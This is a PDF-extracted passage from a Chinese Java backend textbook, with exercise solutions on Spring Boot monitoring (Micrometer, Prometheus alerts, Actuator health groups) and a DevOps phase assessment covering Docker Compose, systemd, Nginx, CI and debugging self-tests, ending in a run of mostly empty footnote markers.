### 练习 54-12 解答　作者编译并验证：注册这两个过滤器后，指标 id 中都带有 region=cn-east-1 ，以

### tomcat.sessions 开头的计数器不再被注册：

**Java**

@Configuration

| public class | MetricsFilterConfig |  { |
| --- | --- | --- |
| @Bean |  |  |
| MeterFilter |  | regionTag() { |

 return MeterFilter.commonTags(Tags.of("region", "cn-east-1"));

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

 }

 @Bean MeterFilter denyTomcatSessions() {

 return MeterFilter.denyNameStartsWith("tomcat.sessions"); }

}

### Spring Boot 会把容器中所有 MeterFilter Bean 应用到自动配置的注册表上。同样的效果也可以只用配置完 成： management.metrics.tags.region=cn-east-1 与 management.metrics.enable.tomcat.sessions=false 。 练习 54-13 解答　（1）成功率与告警规则（示例）：

**YAML**

\- alert: MiniMallOrderSuccessRateLow expr: \|

 sum(increase(minimall\_orders\_placed\_total\[10m\])) / ( sum(increase(minimall\_orders\_placed\_total\[10m\]))

 + sum(increase(minimall\_orders\_failed\_total{reason="INTERNAL\_ERROR"}\[10m\])) ) \< 0.95

 for: 10m labels:

 severity: critical annotations:

 summary: "下单成功率低于 95%"

### 这里分母只加上了系统错误 INTERNAL\_ERROR ：库存不足、商品下架是正常的业务结果，算进去会让促销期间

### 频繁误报，它们应该交给 54.10.2 节那样的业务告警。没有流量时分母为 0，结果是 NaN，规则不会触发， 这正好避免了深夜无单时的误报。（2） sum by (instance) (rate(jvm\_gc\_pause\_seconds\_sum\[5m\])) ，单位 是“秒/秒”，例如 0.05 表示 5% 的时间花在 GC 停顿上。

**练习 54-14 解答**　第一个问题： @Timed 由 TimedAspect 实现，Spring Boot 只有在 management.observations.annotations.enabled=true 时才注册这个切面，默认为 false ，注解被完全忽 略。作者实测：关闭时 /actuator/metrics/minimall.products.query 返回 404，打开后出现带 class 、 method 、 exception 标签的 minimall\_products\_query\_seconds 。第二个问题： this.getProduct(id) 是自 调用，不经过 Spring 的代理，切面不会执行（第 29 章）。修复：打开开关；需要计时的内部调用改为通过 另一个 Bean 调用，或者在 listRecommended() 中用编程方式计时：

**Java**

Timer timer = Timer.builder("minimall.products.query").register(registry); ProductResponse product = timer.record(() -\> getProduct(id));

### 注意，这样注册的 Timer 没有 class 、 method 、 exception 标签，而 Prometheus 要求同名指标的标签键

完全一致。作者实测，同名、不同标签键的第二个 Timer 注册失败，只留下一条 WARN（ registration has failed: Prometheus requires that all meters with the same name have the same set of tag keys ），它 记录的数据不会出现在 /actuator/prometheus 中。所以要么换一个名字，要么统一只用一种方式。 **练习 54-15 解答**　GlobalExceptionHandler 用 @RestControllerAdvice 声明，没有限定范围，它对同一上 下文中的所有处理器都生效，包括 Actuator 的端点。非法级别导致 Actuator 抛出

### InvalidEndpointBadRequestException ，它本身带着 400 状态（是 ResponseStatusException 的子类），却 被 @ExceptionHandler(Exception.class) 接住，变成 500 并记录 ERROR。对监控的影响：管理端点与业务 共用端口时，这个 500 会计入 http.server.requests 的 5xx，抬高错误率；ERROR 日志数也会增加，两类

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

告警都可能误报，运维同学还会以为是服务端出了故障。修复：像第 35 章那样，为框架自带状态码的异常单 独处理，保留 4xx（本章工程的做法）：

**Java**

```
@ExceptionHandler(ErrorResponseException.class)
public ResponseEntity<ErrorResponse> handleFramework(ErrorResponseException e,
                                                     HttpServletRequest request) {    if (e.getStatusCode().is4xxClientError()) {
        log.info("client error: {} {}, {}", request.getMethod(), request.getRequestURI(),                e.getMessage());
```

 ` return build(ErrorCode.MALFORMED_REQUEST,  `"请求格式不正确"`, request, List.of());` }

```
    return handleUnexpected(e, request);}
```

修复后实测返回 400 `MALFORMED_REQUEST` ，日志是一行 INFO： `client error: POST` `/actuator/loggers/com.example.minimall.service, 400 BAD_REQUEST "Parameter mapping failure"` 。另一 种思路是用 `basePackages` 把 advice 限定在业务 Controller 所在的包。注意，独立管理端口绕不开这个问 题：作者实测，管理端口上的 404 返回的也是 `GlobalExceptionHandler` 生成的 `ErrorResponse` ，父上下文 中的 advice 对管理端口同样生效。

**练习 54-16 解答**　设置 `management.server.port=8081` 之后，所有管理端点都搬到了 8081，业务端口 8080 上的 `/actuator/health/liveness` 返回 404（作者实测业务端口上的 `/actuator/health` 为 404）。kubelet 认为 404 是探测失败，连续失败达到 `failureThreshold` 后重启容器，新容器启动后同样失败，于是不断重 启。修复方式一：把探针的 `port` 改为 8081（kubelet 直接访问 Pod 的端口，不受 Service 是否暴露 8081 的影响），并确保安全规则允许匿名访问 `health` 。修复方式二：开启

`management.endpoint.health.probes.add-additional-paths=true` ，探针改用业务端口上的 `/livez` 、 `/readyz` （作者实测这两个地址在业务端口上返回 200）。预防：任何与端口、路径有关的修改， 先在测试环境用同样的探针配置部署一次，并配置启动探针，避免把配置错误放大成重启循环。 **练习 54-17 解答**　健康组的成员要写**组件名**，数据库指示器的组件名是 `db` ，不是 `mysql` 。Spring Boot 默 认在启动时校验组成员（ `validate-group-membership` 默认为 `true` ），找不到就拒绝启动。正确的名字可以 从 `/actuator/health` 的 `components` 中直接看到（用运维账号或临时打开 `show-components` ），本章工程中 是 `db` 、 `diskSpace` 、 `paymentChannel` 、 `ping` 、 `rabbit` 、 `redis` 、 `ssl` 等；自定义指示器的组件名是 Bean 名去掉 `HealthIndicator` 后缀。不要把校验关掉：关掉之后，拼错的成员会被静默忽略，就绪检查看起来正 常，实际上根本没有检查数据库，故障时才发现，代价大得多。修复： `include: readinessState,db` 。 **练习 54-18 解答**　作者在本章工程中的实测结果如下（RabbitMQ 是验证环境中的共享实例，作者没有停止 它，这一行请读者自己测量）：

| **场景** | `/actuator/health` | `/livez` | `/readyz` | **商品查询、下单** |
| --- | ---: | ---: | ---: | --- |
| Redis 未启动 | 503 | 200 | 200 | 正常（200、201） |
| 模拟支付服务停止 | 503 | 200 | 200 | 正常（不依赖支付通道） |
| 数据源不可用 | 503 | 200 | 503 | 500 `INTERNAL_ERROR` |
| RabbitMQ 停止（预期） | 503 | 200 | 200 | 取决于消息发送是否有降级 |

判断标准是 54.4.4 节的两个问题：没有这个依赖，实例还能不能做有用的事；它的故障是否所有实例共享。 如果你的结果与设计不符，例如 Redis 停掉后下单接口超时，就说明缓存访问缺少超时与降级（第 45 章），

Java 后端开发完整自学教材 · 第四卷 第 54 章 监控与可观测性

这正是演练的价值。 **练习 54-19 解答**　参考步骤与观察点：启动后在 Prometheus 的 Status → Targets 中确认 `minimall` 为 UP，常见的失败原因有三种：Linux 上没有配置 `host-gateway` ，导致 `host.docker.internal` 解析失败；端 点要求认证而 Prometheus 没有配置 `basic_auth` ，抓取得到 401； `metrics_path` 写成了默认的 `/metrics` ，抓取得到 404。制造 5xx 后，在 Alerts 页面可以看到 `MiniMallHighErrorRate` 先处于 Pending （条件成立，但 `for: 5m` 还没有满足），5 分钟后变为 Firing，Alertmanager 在 `group_wait` 之后把告警 发往 webhook；恢复后，因为配置了 `send_resolved: true` ，还会收到一条恢复通知。如果 Grafana 面板显 示 No data，先检查数据源的 uid 是否与看板 JSON 中的 `prometheus` 一致，再把面板中的 PromQL 复制到 Prometheus 的查询页面单独执行，确认指标名与标签是否匹配。时间线至少记录：开始制造故障、告警进入 Pending、告警 Firing、收到通知、故障恢复、收到恢复通知六个时刻，这也是复盘报告中时间线的写法。 按 54.12.1 节的七个步骤，记录可以这样写：**告警**，记下收到 Firing 通知的时刻；**看指标定范围**，看板上 5xx 比例从哪一刻开始上升、涉及哪些接口和实例，起点与停掉 MySQL 的时刻吻合，同一时间没有发布；**止** **血**，真实故障中先保留现场（错误日志、必要时一次线程转储），再按情况回滚、降级或切换数据库，这次演 练的止血就是重新启动 MySQL，记下动手时刻与曲线恢复的时刻；**查日志与链路**，按错误码或 traceId 找到 失败的请求，确认失败发生在获取数据库连接这一步；**定位根因**，数据库不可用；**修复**，演练中恢复 MySQL 即可，真实故障还要解决数据库为什么不可用；**复盘**，写清时间线、根因、影响面（5xx 持续了多久、影响了 哪些接口和多少请求）和改进项，例如从故障开始到收到通知用了多久、 `for: 5m` 是否太长。

## Java 后端开发完整自学教材 · 第四卷 Phase 8 阶段验收：运维与部署（DevOps & Deployment）

# Phase 8 阶段验收：运维与部署（DevOps & Deployment）

**阶段验收** **验收原则** 本阶段要证明你能把代码变成稳定运行的服务——在 Linux 上运行和排查 Spring Boot 应用，用 Docker 与 Compose 一键拉起完整环境，通过 systemd 与 Nginx 部署上线，用 GitHub Actions 自动 构建测试，并用 Actuator 与指标判断系统是否健康；通过标准是标为 MUST 的能力全部有证据，3 个 实操任务均达到 70 分且没有触发否决项。

## 能力清单

我能用 `cd` 、 `ls -la` 、 `less` 、 `tail -f` 、 `grep` 、 `find` 在服务器上快速定位并过滤日志。 **MUST KNOW** 我能用 `ps` 、 `jps` 、 `ss -tlnp` 、 `lsof` 查看进程与端口，说出 `kill -15` 与 `kill -9` 的区别。

**MUST KNOW**

我能解释 rwx 权限，用 `chmod` 、 `chown` 修复 Permission denied，并说明为什么不用 root 运行应用。

**MUST KNOW**

我能编写 systemd 单元文件托管 jar，用 `systemctl` 与 `journalctl` 查看状态和日志。 **MUST KNOW** 我能按“读日志 → 配置 → 端口 → 依赖服务 → 资源”的顺序排查应用启动失败。 **MUST KNOW** 我能解释镜像与容器、容器与虚拟机的区别，熟练使用 `docker run` 、 `ps` 、 `logs` 、 `exec` 、 `inspect` 。

**MUST KNOW**

我能编写多阶段构建的 Spring Boot Dockerfile（依赖缓存、非 root 用户、 `MaxRAMPercentage` ）。

**MUST KNOW**

我能解释“容器里的 localhost 不是宿主机”，用自定义网络与服务名连接 MySQL。 **MUST KNOW** 我能编写 `compose.yaml` 拉起 app、MySQL、Redis、RabbitMQ，配置 healthcheck、 `depends_on` 条

件、数据卷与环境变量，并根据退出码 137、143 判断原因。 **MUST KNOW** 我能用环境变量与 profile 管理生产配置，保证密钥不进入 Git 与镜像。 **MUST KNOW** 我能配置 Nginx 反向代理（ `proxy_pass` 、转发头、 `client_max_body_size` 、超时），并区分 502 与

504。 **MUST KNOW** 我能编写 GitHub Actions 工作流：push 与 PR 时执行 `mvn -B verify` ，合并到 main 后构建镜像并推

送到 GHCR。 **MUST KNOW** 我能暴露并保护 Actuator 端点，配置 liveness 与 readiness 健康组。 **MUST KNOW** 我能按“告警 → 指标 → 止血 → 日志与链路 → 根因 → 修复 → 复盘”处理线上问题，并写出上线检查

清单与回滚方案。 **MUST KNOW** 我能用 Flyway 管理数据库迁移，并说明为什么不能手工修改生产库表结构。 **SHOULD KNOW** 我能用 Micrometer 添加自定义业务指标，并避免标签基数爆炸。 **SHOULD KNOW**

Java 后端开发完整自学教材 · 第四卷 Phase 8 阶段验收：运维与部署（DevOps & Deployment）

## 实操验收任务

**重要说明** **验收规则**

- **闭卷**：可以查 Docker、Compose、Nginx、systemd、GitHub Actions、Spring Boot 的官方文 档与 `man` 手册，不能翻看本书正文、复制以前的配置或让 AI 生成配置。
- **计时**：限时内完成且得分 ≥ 70 为“通过”；超时不超过一半且得分 ≥ 70 为“合格待复测”，一周 后换题重做；其余为“未通过”。
- **否决项**：出现任意一项即判为未通过。保存配置文件、命令与真实输出。

### 任务 1　一键启动的 MiniMall 环境（限时 60 分钟）

1. Dockerfile 使用多阶段构建： `maven:3.9-eclipse-temurin-21` 编译打包， `eclipse-temurin:21-jre` 运 行；先复制 `pom.xml` 再复制源码以利用缓存；以非 root 用户运行；设置 `-XX:MaxRAMPercentage=75.0` ； 配好 `.dockerignore` 。
2. `compose.yaml` 包含 app、mysql（ `mysql:8.4` ）、redis（ `redis:7.4` ）、rabbitmq（ `rabbitmq:4.1-` `management` ），不写过时的 `version` 字段。
3. 三个中间件都配置 healthcheck，app 用 `depends_on` 的 `condition: service_healthy` 等待它们就绪； app 自己也配置 healthcheck（请求就绪检查 `/actuator/health/readiness` ，需开启 `management.endpoint.health.probes.enabled` ）；MySQL 数据使用命名卷，初始化 SQL 挂载到 `/docker-entrypoint-initdb.d` 。
4. app 通过环境变量获得 `SPRING_DATASOURCE_URL` （主机名为服务名 `mysql` ）、 `SPRING_DATA_REDIS_HOST` 、 `SPRING_RABBITMQ_HOST` 与密码；密码放在不提交到 Git 的 `.env` 中。
5. app 设置 `restart: unless-stopped` ，只对外暴露 8080。 **验收标准**：在一台干净的机器上执行 `docker compose up -d` ，2 分钟内 `docker compose ps` 显示全部服务健 康， `curl http://localhost:8080/actuator/health` 返回 UP；执行 `docker compose down` 后再 `up` ，数据仍 在； `docker compose down -v` 后数据被清空； `docker compose exec app id` 显示非 root 用户； `docker` `history` 与镜像内容中找不到任何密码。

**评分要点（满分 100）**：Dockerfile 25 分；Compose 结构与网络 20 分；健康检查与启动顺序 20 分；数 据卷 15 分；配置与密钥管理 20 分。**否决项**：密码写进镜像或提交到仓库；app 用 `localhost` 连接 MySQL。

### 任务 2　Linux 部署与故障演练（限时 90 分钟）

在 WSL2 或 Linux 虚拟机上手动部署 MiniMall jar：

1. 创建专用用户 `minimall` 与目录 `/opt/minimall` ，设置正确的属主与权限。
2. 编写 `minimall.service` ： `User=minimall` 、 `WorkingDirectory` 、 `ExecStart` 使用 prod profile、 `Restart=on-failure` 、密钥通过 `EnvironmentFile` 注入；设置开机自启。
3. 安装 Nginx，把 80 端口反向代理到 8080，传递 `Host` 、 `X-Real-IP` 、 `X-Forwarded-For` 、 `X-Forwarded-` `Proto` ；应用设置 `server.forward-headers-strategy: native` ，并只把 Nginx 的地址（ `127\.0\.0\.1` ） 配置为受信任的代理。

Java 后端开发完整自学教材 · 第四卷 Phase 8 阶段验收：运维与部署（DevOps & Deployment）

4. 故障演练：(a) 把数据库密码改错，从 `journalctl -u minimall` 中找到原因；(b) 停止应用，访问 Nginx 得到 502，解释原因；(c) 向一个文件上传接口（可以自己写一个只接收 multipart 文件的测试接口）上 传 5MB 的文件得到 413，同时调整 Nginx 的 `client_max_body_size` 与应用的

`spring.servlet.multipart.max-file-size` 、 `max-request-size` 后成功（只调 Nginx 时，请求会被应用

默认的 1MB 上限再次拒绝）。

5. 写一份一页纸的上线检查清单与回滚手册。

**验收标准**：重启服务器后应用自动启动；应用日志中的客户端 IP 是真实来源地址而不是 127.0.0.1；3 个故障 都有“现象 → 定位命令 → 根因 → 修复”的记录。

**评分要点（满分 100）**：用户、目录与权限 15 分；systemd 单元 25 分；Nginx 配置 20 分；故障演练 30 分；检查清单与回滚手册 10 分。**否决项**：以 root 用户运行应用；为了省事执行 `chmod 777` 。

### 任务 3　CI/CD 与监控（限时 60 分钟）

1. 编写 `.github/workflows/ci.yml` ：push 与 pull\_request 时用 `actions/checkout@v4` 、 `actions/setup-` `java@v4` （ `distribution: temurin` 、 `java-version: '21'` 、 `cache: maven` ）执行 `mvn -B verify` ；push 到 main 时构建镜像并推送到 GHCR（声明 `permissions: packages: write` ）。
2. 为 main 开启分支保护：PR 必须通过 CI 检查才能合并。
3. Actuator 只暴露 `health` 、 `info` 、 `prometheus` ；配置 liveness 与 readiness 健康组：readiness 只包含

数据库这类硬依赖；Redis 有降级方案，不可用时 liveness 与 readiness 都保持 UP，只让整体健康变为 DOWN 并告警（第 54 章 54.4.4、54.4.5 节）。

4. 添加自定义指标 `minimall.orders.placed` （Counter），确认 `/actuator/prometheus` 中出现 `minimall_orders_placed_total` （不要用 `created` 结尾：Micrometer 会把 `_created` 当作保留后缀去 掉，第 54 章）。

**验收标准**：故意提交一个失败的测试，PR 无法合并；修复后合并，GHCR 中出现带 commit SHA 标签的镜 像； `/actuator/env` 返回 404；停止 Redis 后 liveness 与 readiness 仍为 UP、商品详情降级查库；停止 MySQL 后 readiness 返回 503，liveness 仍为 UP。

**评分要点（满分 100）**：CI 工作流 30 分；镜像构建与推送 20 分；分支保护 10 分；端点暴露与健康组 25 分；自定义指标 15 分。**否决项**：把服务器密码或私钥明文写进工作流文件。

## 概念自测

1. `kill -15` 与 `kill -9` 有什么区别？Spring Boot 收到 SIGTERM 后会发生什么？
2. 目录的 `x` 权限意味着什么？
3. `nohup java -jar app.jar &` 与 systemd 托管有什么区别？
4. Dockerfile 中 `CMD` 与 `ENTRYPOINT` 有什么区别？
5. 为什么 Spring Boot 的 Dockerfile 要先复制 `pom.xml` 、再复制 `src` ？
6. 命名卷与绑定挂载有什么区别？ `docker compose down -v` 会带来什么后果？
7. `depends_on` 只写服务名，能保证 app 启动时 MySQL 已经可用吗？
8. 容器退出码 137 通常意味着什么？
9. Nginx 返回 502 与 504 分别说明什么？

Java 后端开发完整自学教材 · 第四卷 Phase 8 阶段验收：运维与部署（DevOps & Deployment）

10. 经过反向代理后，应用记录的客户端 IP 全是 127.0.0.1，为什么？怎样修复？
11. 持续集成、持续交付与持续部署有什么区别？
12. liveness 与 readiness 有什么区别？缓存有降级方案时，Redis 不可用应该影响哪一个？
13. 为什么不能把 userId 作为指标的标签？

# 调试自测

### 每题先写出排查思路（可能原因 → 验证方法 → 根本原因 → 修复），再对照参考答案。

## 调试自测 1　app 容器反复重启

**YAML**

services: app:

 environment: SPRING\_DATASOURCE\_URL: jdbc:mysql://localhost:3306/minimall?serverTimezone=UTC

app-1 \| Caused by: com.mysql.cj.exceptions.CJCommunicationsException: Communications link failure app-1 \| ...

app-1 \| Caused by: java.net.ConnectException: Connection refused

## 调试自测 2　systemd 服务启动失败

$ journalctl -u minimall -n 3 Mar 01 08:30:05 web-01 java\[2481\]: Error: Unable to access jarfile /opt/minimall/minimall.jar Mar 01 08:30:05 web-01 systemd\[1\]: minimall.service: Main process exited, code=exited, status=1/FAILURE Mar 01 08:30:05 web-01 systemd\[1\]: minimall.service: Failed with result 'exit-code'. $ ls -l /opt/minimall/minimall.jar

-rw------- 1 root root 52428800 Mar 1 08:20 /opt/minimall/minimall.jar

## 调试自测 3　上线后所有接口返回 502

2026/03/01 08:31:12 \[error\] 1234#1234: \*15 connect() failed (111: Connection refused) while connecting to upstream, client: 203.0.113.10, server: minimall.example.com, request: "GET /api/products HTTP/1.1", upstream: "http://127.0.0.1:8080/api/products", host: "minimall.example.com"

### systemctl status minimall 显示服务处于 active (running)。

# 自评量表

| **能力维度** | **入门（1 分）** | **合格（2 分）** | **熟练（3 分）** |
| --- | --- | --- | --- |
| Linux 操作 | 会 cd 、 ls | 能查日志、进程、端口与权限 | 能快速定位磁盘、内存与 OOM 问题 |
| 服务托管 | 能前台运行 jar | 能写 systemd 单元并排查启动失败 | 能设计目录、用户、日志与回滚方案 |
| Docker | 会 docker run | 能写多阶段 Dockerfile 并排查容器问题 | 能优化镜像体积、缓存与安全 |

Java 后端开发完整自学教材 · 第四卷 Phase 8 阶段验收：运维与部署（DevOps & Deployment）

| **能力维度** | **入门（1 分）** | **合格（2 分）** | **熟练（3 分）** |
| --- | --- | --- | --- |
| Compose 与配置 | 能启动单个容器 | 能编排完整环境并管理密钥与数据卷 | 能设计健康检查与启动顺序 |
| 部署与反向代理 | 知道 Nginx 是什么 | 能配置反向代理并区分 502 与 504 | 能完成 HTTPS、上传限制与转发头的完整配置 |
| CI/CD 与可观测性 | 知道 CI 的概念 | 能写 CI 工作流并暴露安全的健康检查 | 能设计质量门禁、业务指标与故障处理流程 |

### 打分方法：每个维度记 1～3 分，“合格”和“熟练”必须有证据；6 个维度都不低于 2 分即达到本阶段要

### 求。

## 未通过怎么办

| **常见短板** | **回到哪里** | **补救练习** |
| --- | --- | --- |
| 命令不熟、查日志慢 | 第 50 章 50.6、50.7、50.10、50.11 | 在 WSL2 中完成 50.17 节的实战训练，逐个复现并排查其中的六类启动失败 |
| systemd 与权限问题 | 第 50 章 50.9、50.12、50.17 | 逐行重写 `minimall.service` ，并故意制造一次权限错误 |
| 容器起不来 | 第 51 章 51.5–51.8、51.14 | 用 `docker logs` 、 `exec` 、 `inspect` 排查本阶段的调试自测 1 |
| Compose 编排混乱 | 第 51 章 51.12、51.13 | 从空目录重写 `compose.yaml` ，逐个服务加入并验证健康状态 |
| 反向代理与生产配置 | 第 52 章 52.3、52.9、52.14 | 复现 502、504、413 三种错误并逐一修复 |
| CI 与监控不会配 | 第 53 章 53.4–53.9；第 54 章54.3–54.5 | 为自己的项目配置 CI，并添加一个自定义指标 |

## 进入下一阶段的条件

1. 能力清单中 14 条 MUST 全部打勾，且每条都有证据。
2. 3 个实操任务均为“通过”，或“合格待复测”且已完成复测。
3. 概念自测 13 题至少答对 11 题，答错的题回到对应章节重学后重答。
4. 调试自测 3 题都能写出完整的排查思路，自评量表中没有 1 分的维度。

### 知识连接 与 Phase 9 的知识连接

- Actuator 指标与日志 → 第 59 章用数据定位慢接口，第 61 章故障排查手册。
- Docker 与 Compose → 第 58 章迷你项目的扩展挑战：用 Compose 编排全部微服务，并为每个服 务配置健康检查。
- 负载均衡与健康检查 → 第 60 章系统设计中的水平扩展与高可用。

Java 后端开发完整自学教材 · 第四卷 Phase 8 阶段验收：运维与部署（DevOps & Deployment）

**Phase 8 运维与部署** 工程进阶 **Phase 9 进阶后端** 综合实战

Linux、Docker、Nginx、CI/CD、监 代码质量、模式、性能、系统设计、 控 排障

**Phase 10 综合项目**

LearnHub 12 个 Stage

## 参考答案

### 概念自测答案

1. `kill -15` 发送 SIGTERM，进程可以收尾后退出； `kill -9` 发送 SIGKILL，进程被立即终止，无法清理资 源。Spring Boot 收到 SIGTERM 后关闭应用上下文；Spring Boot 3.4 起 `server.shutdown` 默认就是 `graceful` ，会先停止接收新请求、等待处理中的请求完成（默认最多 30 秒），再关闭连接池等资源。
2. 对目录而言， `x` 表示可以进入该目录并访问其中的文件；没有 `x` ，即使知道文件名也无法打开。
3. `nohup ... &` 只是让进程在退出终端后继续运行，没有崩溃自动重启、开机自启、统一日志与资源管理； systemd 提供这些能力，是生产环境的推荐方式。
4. `ENTRYPOINT` 定义容器启动时固定执行的程序， `CMD` 提供默认参数或默认命令； `docker run` 后追加的参 数会替换 `CMD` ，而 `ENTRYPOINT` 只能用 `--entrypoint` 显式覆盖。
5. 镜像按指令分层缓存。依赖很少变化，先复制 `pom.xml` 并下载依赖，这一层可以被缓存；只改源码时只需 重新编译，构建快得多。
6. 命名卷由 Docker 管理，适合数据库数据；绑定挂载把宿主机的目录映射进容器，适合配置与开发时的代 码。 `down -v` 会同时删除命名卷，数据库数据随之丢失。
7. 不能，它只保证容器的启动顺序。需要为 MySQL 配置 healthcheck，并使用 `condition:` `service_healthy` 。
8. 137 = 128 + 9，表示进程被 SIGKILL 杀死，最常见的原因是超出内存限制被内核终止，也可能是 `docker` `kill` 或 `docker stop` 等待超时，用 `docker inspect` 的 `OOMKilled` 区分；143 = 128 + 15，表示收到 SIGTERM 后退出，对 Java 应用来说通常是正常停止。
9. 502 说明 Nginx 无法从上游得到有效响应，例如应用没启动、端口写错、连接被拒绝；504 说明上游在 超时时间内没有响应，例如应用处理太慢或 Nginx 的超时设置过短。

10. 应用看到的 TCP 连接来自 Nginx。需要在 Nginx 中设置 `X-Real-IP` 、 `X-Forwarded-For` 、 `X-Forwarded-` `Proto` 等转发头，并在 Spring Boot 中设置 `server.forward-headers-strategy: native` 、只信任 Nginx 的地址，让应用从可信代理传来的头中解析真实客户端 IP；不要自己取 `X-Forwarded-For` 的第一个值， 它可以被客户端伪造。
11. 持续集成是每次提交都自动构建与测试；持续交付是让主分支始终处于可发布状态，发布由人工触发；持 续部署则在通过流水线后自动发布到生产环境。
12. liveness 回答“进程是否还能正常工作、是否需要重启”，readiness 回答“现在能否接收流量”。缓存 有降级方案时，两者都不应受影响。Redis 不可用时重启应用解决不了问题，所有实例一起重启反而会形 成重启风暴，所以它不能进入 liveness；它也不应进入 readiness：Redis 是所有实例共享的依赖，一旦 故障，所有实例会同时被摘除流量，连本可以降级查库的请求也无法处理。应让应用降级运行，只让整体

Java 后端开发完整自学教材 · 第四卷 Phase 8 阶段验收：运维与部署（DevOps & Deployment）

健康为 DOWN 并告警；readiness 只包含没有它就什么都做不了的硬依赖，例如数据库（第 54 章

54.4.5 节）。

13. 每个不同的标签值都会生成一条独立的时间序列，用户 id 这类无界取值会让时间序列数量爆炸，耗尽监 控系统的内存与存储。用户级别的信息应写进日志或链路追踪。

### 调试自测答案

**调试自测 1**

**可能原因（Possible Causes）**：1. 数据库地址写成了 `localhost` ；2. MySQL 尚未就绪 app 就开始连接；

3. 两个容器不在同一网络。

**排查过程（Investigation）**： `docker compose logs app` 显示连接被拒绝； `docker compose exec app` 进入

容器后尝试连接 `localhost:3306` 失败，连接 `mysql:3306` 成功； `docker compose ps` 中 mysql 状态为 healthy。

**根本原因（Root Cause）**：每个容器都有自己的网络命名空间，容器里的 `localhost` 指向 app 容器自身， 那里没有 MySQL。

**修复（Fix）**：改为 `jdbc:mysql://mysql:3306/minimall?serverTimezone=UTC&characterEncoding=utf8` ，并保

留 healthcheck 与 `condition: service_healthy` 。

**预防（Prevention）**：Compose 中服务之间一律使用服务名通信； `localhost` 只用于本机直接运行的场

景。

**调试自测 2**

**可能原因（Possible Causes）**：1. jar 路径写错；2. 运行服务的用户没有读取 jar 的权限；3. `WorkingDirectory` 不存在。

**排查过程（Investigation）**：路径存在，但 `ls -l` 显示文件属主为 root、权限为 `-rw-------` ；查看单元文

件中的 `User=minimall` 。

**根本原因（Root Cause）**：服务以 `minimall` 用户运行，而 jar 只有 root 能读，Java 启动器无法打开文

件。

**修复（Fix）**：执行 `sudo chmod 644 /opt/minimall/minimall.jar` ，然后 `sudo systemctl restart` `minimall` 。jar 保持属于 root：应用能读取、运行它，却不能篡改自己的代码（第 50 章 50.16.3 节的部署脚 本也是这样设置的）。

**预防（Prevention）**：部署脚本在复制文件后统一设置属主与权限；不要用 `chmod 777` 或改成 root 运行来

“解决”问题。

**调试自测 3**

**可能原因（Possible Causes）**：1. 应用实际监听的端口不是 8080；2. 应用只监听了其他地址；3. 应用仍在 启动中。

**排查过程（Investigation）**：错误日志显示连接 `127.0.0.1:8080` 被拒绝； `sudo ss -tlnp | grep java` 发

现 Java 进程监听的是 9090；查看 `application-prod.yml` ，其中设置了 `server.port: 9090` 。

Java 后端开发完整自学教材 · 第四卷 Phase 8 阶段验收：运维与部署（DevOps & Deployment）

**根本原因（Root Cause）**：生产配置的端口与 Nginx 的 upstream 不一致，Nginx 连接 8080 时没有任何 进程在监听。

**修复（Fix）**：统一端口：改应用配置时重启应用；改 upstream 时先 `sudo nginx -t` 检查配置，再 `sudo`

`systemctl reload nginx` 。

**预防（Prevention）**：把端口写进上线检查清单；部署完成后用 `curl` 分别验证应用端口与 Nginx 入口。

---

[^8]: 

[^9]: 

[^10]: 

[^11]: 

[^12]: 

[^13]: 

[^14]: 

[^16]: 

[^17]: 

[^21]: 

[^25]: 

[^26]: 

[^36]: 

[^37]: 

[^38]: 

[^39]: 

[^41]: 

[^44]: 

[^45]: 

[^46]: 

[^47]: 

[^53]: 

[^57]: 

[^58]: 

[^62]: 

[^64]: 

[^65]: 

[^66]: 

[^67]: 

[^68]: 

[^69]: 

[^70]: 

[^73]: 

[^74]: 

[^75]: 

[^76]: 

[^77]: 

[^78]: 

[^81]: 

[^82]: 

[^85]: 

[^86]: 

[^88]: 

[^89]: 

[^91]: 

[^99]: 

[^100]: 

[^102]: 

[^107]: 

[^110]: 

[^111]: 

[^115]: 

[^116]: 

[^118]: 

[^119]: 

[^123]: 

[^124]: 

[^128]: 

[^130]: 

[^131]: 

[^132]: 

[^133]: 

[^134]: 

[^138]: 

[^139]: 

[^140]: 

[^145]: 

[^146]: 

[^147]: 

[^148]: 

[^149]: 

[^150]: 

[^151]: 

[^152]: 

[^153]: 

[^155]: 

[^156]: 

[^158]: 

[^3]: 

[^29]: `:2026-11-02T01:27:59.608Z ERROR 69768 --- [minimall] [http-nio-8080-exec-8]`

[^160]: 

[^163]: 

[^167]: 

[^168]: 

[^169]: 

[^170]: 

[^171]: 

[^172]: 

[^648]: `48 app/minimall.jar`

[^686]: `56 jdk.jcmd/sun.tools.jps.Jps` `$ jps -lv`

[^648]: `48 app/minimall.jar -Duser.timezone=UTC -Xms256m -Xmx512m`

[^174]: 

[^175]: 

[^179]: 

[^182]: 

[^183]: 

[^184]: 

[^185]: 

[^191]: 

[^192]: 

[^193]: 

[^195]: 

[^202]: 

[^203]: 

[^206]: 

[^207]: 

[^211]: 

[^212]: 

[^213]: 

[^214]: 

[^215]: 

[^216]: 

[^2]: `     2 500 `

[^1]: `     1 409 `

[^1]: `     1 404 ` `/api/orders 31` `/api/orders 64`

[^217]: 

[^273]: `GET /actuator/health`

[^211]: `POST /api/orders`

[^66]: `POST /api/orders`

[^218]: 

[^220]: 

[^221]: 

[^222]: 

[^223]: 

[^224]: 

[^225]: 

[^226]: 

[^229]: 

[^230]: 

[^231]: 

[^235]: 

[^236]: 

[^237]: 

[^238]: 

[^3]: `c1d5e7f9a2b   bridge    bridge    local`

[^240]: 

[^241]: 

[^243]: 

[^244]: 

[^245]: 

[^247]: 

[^248]: 

[^202]: `6-11-02T01:30:08.272Z  INFO ... Started MiniMallApplication in 9.396 seconds`

[^249]: 

[^250]: 

[^252]: 

[^253]: 

[^254]: 

[^255]: 

[^256]: 

[^261]: 

[^263]: 

[^266]: 

[^267]: 

[^269]: 

[^271]: 

[^274]: 

[^275]: 

[^276]: 

[^277]: 

[^278]: 

[^279]: 

[^280]: 

[^281]: 

[^284]: 

[^285]: 

[^286]: 

[^287]: 

[^288]: 

[^290]: 

[^292]: 

[^293]: 

[^295]: 

[^298]: 

[^299]: 

[^301]: 

[^302]: 

[^303]: 

[^304]: 

[^305]: 

[^308]: 

[^309]: 

[^127]: 0.0.1:8080

[^127]: 0.0.1:8082 /var/www/minimall 客户端 HTTPS 443 Nginx 反向代理 / 静态文件 前端页面

[^310]: 

[^311]: 

[^314]: 

[^315]: 

[^316]: 

[^317]: 

